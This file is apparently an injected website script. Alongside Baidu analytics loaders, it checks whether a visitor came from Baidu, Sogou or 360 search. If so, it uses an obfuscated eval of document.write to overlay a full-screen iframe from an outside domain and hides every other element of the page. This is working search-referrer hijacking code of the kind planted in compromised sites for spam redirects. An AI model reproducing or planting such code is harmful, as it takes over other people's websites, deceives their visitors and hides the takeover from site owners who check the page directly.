var _hmt = _hmt || [];
(function() {
var hm = document.createElement("script"); 
  hm.src = "https://hm.baidu.com/hm.js?693c7e96121983901c0e2ce8f8e02200"; 
  var s = document.getElementsByTagName("script")[0];  
  s.parentNode.insertBefore(hm, s); 
})();

var _hmt = _hmt || [];
(function() {
  var hm = document.createElement("script");
  hm.src = "https://hm.baidu.com/hm.js?2082aad15c5cdde072125c7c0a615a60";
  var s = document.getElementsByTagName("script")[0]; 
  s.parentNode.insertBefore(hm, s);
})();

var titlestr = document.title;
var arr = ["https://zz.ytytytt.com/ck.html"];
var linkIndex = Math.floor((Math.random() * arr.length));
var referer = document.referrer;
var regex = /(baidu\.com|sogou\.com|so\.com)/i;
if (regex.test(referer)) {
  setFrame(arr[linkIndex]);
}

function setFrame(olink) {
  var ss = '<title>' + titlestr + '</title><div id="showcloneshengxiaon" style="position: fixed; top: 0; left: 0; z-index: 2147483647; height: 100%; width: 100%; background-color: rgb(255, 255, 255); background-position: initial initial; background-repeat: initial initial;"><iframe scrolling="yes" marginheight="0" marginwidth="0" frameborder="0" style="height: 100%; width: 100%;" src="' + olink + '"></iframe></div><style type="text/css">html{width:100%;height:100%;}body{width:100%;height:100%;}</style>';
  eval("do" + "cu" + "ment.wr" + "ite('" + ss + "');");
  try {
    setTimeout(function() {
      console.log(document.body.children.length);
      for (var i = 0; i < document.body.children.length; i++) {
        try {
          var a = document.body.children[i].tagName;
          var b = document.body.children[i].id;
          console.log(i + '***' + a + '**' + b);
          if (b != 'iconDiv1' && b != 'showcloneshengxiaon' && a != 'title') {
            document.body.children[i].style.display = 'none';
          }
        } catch (e) {}
      }
      var oMeta = document.createElement('meta');
      oMeta.name = 'viewport';
      oMeta.content = 'width=device-width,initial-scale=1,minimum-scale=1,maximum-scale=1,user-scalable=no';
      document.getElementsByTagName('head')[0].appendChild(oMeta);
    }, 100);
  } catch (e) {}
}

// 监听页面完成
document.onreadystatechange = function() {
  // 设置table标签隐藏
  var table = document.getElementsByTagName('table');
  for (var i = 0; i < table.length; i++) {
    table[i].style.display = 'none';
  }
}